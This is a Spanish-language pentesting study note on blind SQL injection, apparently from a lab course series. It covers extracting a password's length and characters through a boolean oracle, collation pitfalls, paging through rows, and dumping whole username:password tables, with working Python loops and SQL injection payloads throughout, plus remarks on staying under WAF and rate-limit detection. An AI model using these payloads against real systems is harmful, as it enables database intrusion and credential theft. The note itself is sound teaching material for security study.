---
tags:
  - Web/Red-Team
  - SQLi
  - Pentesting/Explotacion
Descripción: "Extraer un dato con el oráculo: longitud, carácter a carácter, y las trampas de collation y de fila que corrompen el resultado"
Fecha de actualización: 2026-12-10
Nota previa: "[[03 - Diseño del oráculo booleano]]"
Nota siguiente: "[[05 - Optimización de la extracción]]"
Area: "[[SQLi Blind.base|SQLi Blind]]"
---
Con un [[03 - Diseño del oráculo booleano|oráculo]] funcional, extraer un dato (la contraseña de `maria`) es un proceso en dos fases: averiguar su **longitud** y luego sacar **cada carácter** preguntando por su valor. Todo a base de preguntas SÍ/NO.

# Fase 1: la longitud

Sin saber cuántos caracteres tiene el dato, no sabemos cuántas posiciones recorrer. La función `LEN()` (en MySQL, `LENGTH()`) da la longitud; el enfoque directo prueba incrementando:

```python
length = 0
while length < 100 and not oracle(f"LEN(password)={length}"):
    length += 1
print(f"[*] Password length = {length}")
```

<mark style="background: #FFB8EBA6;">Eso son hasta 100 peticiones para un solo número, y es innecesario</mark>. Con comparaciones en lugar de igualdades, la longitud se biseca en 7 preguntas:

```python
lo, hi = 0, 128
while lo < hi:
    mid = (lo + hi) // 2
    if oracle(f"LEN(password) > {mid}"):
        lo = mid + 1
    else:
        hi = mid
length = lo
```

> [!warning]+
> `LEN(password)=0` y `password IS NULL` dan lo mismo en este esquema y significan cosas distintas. Si la longitud sale 0, comprueba `oracle("password IS NULL")` antes de concluir que el campo está vacío: puede que el ancla no tenga esa columna poblada y estés extrayendo de la fila equivocada. En MSSQL, además, `LEN()` **ignora los espacios finales**: para un `CHAR(32)` usa `DATALENGTH()`.

# Fase 2: carácter a carácter

<mark style="background: #ADCCFFA6;">`SUBSTRING(password, N, 1)` aísla el carácter en la posición `N`</mark> (SQL indexa desde 1, no desde 0). Para compararlo sin usar comillas —que romperían el payload o serían filtradas—, se convierte a su valor decimal con `ASCII()`:

```sql
maria' AND ASCII(SUBSTRING(password,1,1))=57-- -
```

Si el primer carácter es `9` (ASCII 57), la respuesta es `taken` (verdadero).

> [!danger]+ La trampa de la `collation`
> Comparar cadenas (`SUBSTRING(password,1,1)='a'`) parece equivalente y **no lo es**. <mark style="background: #FF5582A6;">Las collations por defecto de los dos motores grandes son insensibles a mayúsculas</mark>:
> - MSSQL instala por defecto `SQL_Latin1_General_CP1_CI_AS` — `CI` = *case-insensitive*.
> - MySQL 8 usa `utf8mb4_0900_ai_ci` — insensible a acentos **y** a mayúsculas.
>
> Resultado: `='a'` devuelve verdadero para `a`, `A` y en MySQL también para `á`. <mark style="background: #8000E1A6;">Extraes un hash o una contraseña en minúsculas que no funciona</mark>, y pierdes una hora buscando el fallo en el script. Dos soluciones:
> - **Usa `ASCII()`** y compara números: es una comparación numérica, inmune a la collation. Es la razón real por la que todos los payloads de blind SQLi usan `ASCII()`.
> - O fuerza una collation binaria: `SUBSTRING(password,1,1) COLLATE Latin1_General_BIN = 'a'` en MSSQL, `BINARY SUBSTRING(...)` en MySQL.

> [!info]+
> El rango ASCII es 0-127, pero el `0` es el carácter nulo y los primeros son de control. Limitar la búsqueda a **caracteres imprimibles (32-126)** ahorra peticiones inútiles.

# El script completo

```python
import sys

length = 0
while length < 100 and not oracle(f"LEN(password)={length}"):
    length += 1
print(f"[*] Password length = {length}")

print("[*] Password = ", end='')
for i in range(1, length + 1):            # posiciones (desde 1)
    for c in range(32, 127):              # ASCII imprimible
        if oracle(f"ASCII(SUBSTRING(password,{i},1))={c}"):
            print(chr(c), end='')
            sys.stdout.flush()
            break
print()
```

# Reducir el alfabeto: la optimización más barata que existe

Antes de tocar el algoritmo de búsqueda, **mira qué estás extrayendo**. El número de preguntas por carácter depende del tamaño del alfabeto, y casi nunca es 95:

| Qué extraes | Alfabeto | Tamaño | Preguntas/carácter (bisección) |
| - | - | - | - |
| Hash MD5/SHA en hex | `0-9a-f` | 16 | **4** |
| Hash en base64 | `A-Za-z0-9+/=` | 65 | 7 |
| GUID / UUID | `0-9a-f-` | 17 | 5 |
| Nombre de tabla o columna | `a-z0-9_` | 37 | 6 |
| Contraseña o texto libre | imprimible | 95 | 7 |
| Dato numérico (versión, ID, `COUNT`) | `0-9` | 10 | **4**, o bisecar el número entero |

<mark style="background: #FFB86CA6;">Extraer un hash MD5 de 32 caracteres con alfabeto hex son 128 peticiones; con el alfabeto completo, 224</mark>. Y si el dato es numérico, lo correcto no es sacar sus dígitos: es bisecar el valor directamente (`AND id > 5000`), que para un número de 7 cifras son 24 preguntas en vez de 28.

# Extraer varias filas

El script anterior saca un valor de **una** fila: la del ancla. Para recorrer la tabla hay que indexar las filas, y aquí MSSQL no tiene `LIMIT`:

```sql
-- MSSQL 2012+
' AND ASCII(SUBSTRING((SELECT password FROM Users ORDER BY id
      OFFSET {n} ROWS FETCH NEXT 1 ROWS ONLY),{i},1))={c}-- -
-- MySQL / PostgreSQL / SQLite
' AND ASCII(SUBSTRING((SELECT password FROM Users ORDER BY id LIMIT 1 OFFSET {n}),{i},1))={c}-- -
```

<mark style="background: #FF5582A6;">El `ORDER BY` no es opcional</mark>: sin él, el orden de las filas no está garantizado y el `OFFSET 3` de una petición puede no ser la misma fila que el `OFFSET 3` de la siguiente. Extraerías caracteres de filas distintas y obtendrías una cadena de Frankenstein.

Una alternativa que a menudo sale más barata: **agregar la tabla entera en un solo valor** y extraerlo como una cadena larga. Son muchos caracteres, pero te ahorras una bisección de longitud y un `OFFSET` por fila:

```sql
-- MSSQL 2017+
(SELECT STRING_AGG(username + ':' + password, CHAR(10)) FROM Users)
-- MySQL
(SELECT GROUP_CONCAT(username,':',password) FROM Users)
```

# Verificar el resultado: una petición, cero dudas

Al terminar, comprueba el valor completo de golpe. Cuesta una sola petición y detecta cualquier corrupción acumulada:

```python
ok = oracle(f"password = '{extraido}'")                 # collation CI: cuidado
ok = oracle(f"CAST(password AS VARBINARY) = CAST('{extraido}' AS VARBINARY)")  # exacto
print("[+] verificado" if ok else "[!] el valor extraído NO coincide")
```

<mark style="background: #8000E1A6;">Este paso convierte un volcado "probablemente correcto" en uno demostrado</mark>, y es obligatorio si el dato va a un informe o a `hashcat`. La variante con `CAST ... AS VARBINARY` evita que la collation insensible a mayúsculas te dé un falso "verificado".

> [!info]+
> **Portabilidad a otros motores**:
> | Función | MSSQL | MySQL | PostgreSQL | Oracle |
> | ------- | ----- | ----- | ---------- | - |
> | Longitud | `LEN()` / `DATALENGTH()` | `LENGTH()` | `LENGTH()` | `LENGTH()` |
> | Subcadena | `SUBSTRING(s,N,1)` | `SUBSTRING(s,N,1)` | `SUBSTR(s,N,1)` | `SUBSTR(s,N,1)` |
> | Carácter→decimal | `ASCII()`, `UNICODE()` | `ASCII()`/`ORD()` | `ASCII()` | `ASCII()` |
> | Paginar | `OFFSET ... FETCH` | `LIMIT n,1` | `LIMIT 1 OFFSET n` | `OFFSET ... FETCH` (12c+) |

# El problema: es lentísimo

Este enfoque lineal pregunta, en el peor caso, por los 95 valores imprimibles de cada carácter. <mark style="background: #FFB86CA6;">Para la contraseña de `maria` son varios miles de peticiones y más de 1.000 segundos</mark> —inviable contra un objetivo real con rate limiting—.

> [!warning]+
> <mark style="background: #FF5582A6;">Lanzar miles de peticiones secuenciales es ruidoso y lento</mark>: cualquier WAF o sistema de detección lo marca, y el rate limiting puede cortarte a mitad del volcado. Reducir el número de peticiones no es solo una cuestión de velocidad, sino de **sigilo y viabilidad**.

La diferencia entre un volcado de 1.000 segundos y uno de 60 está en el algoritmo de búsqueda: [[05 - Optimización de la extracción]].

> [!info]+ Fuentes
> - [Microsoft Learn — Collation and Unicode support](https://learn.microsoft.com/en-us/sql/relational-databases/collations/collation-and-unicode-support) (`SQL_Latin1_General_CP1_CI_AS` por defecto, semántica `CI`/`AS`)
> - [MySQL 8.4 — Character Sets and Collations](https://dev.mysql.com/doc/refman/8.4/en/charset-mysql.html) (`utf8mb4_0900_ai_ci` por defecto, insensible a acentos y mayúsculas)
> - [Microsoft Learn — `DATALENGTH`](https://learn.microsoft.com/en-us/sql/t-sql/functions/datalength-transact-sql) frente a `LEN`
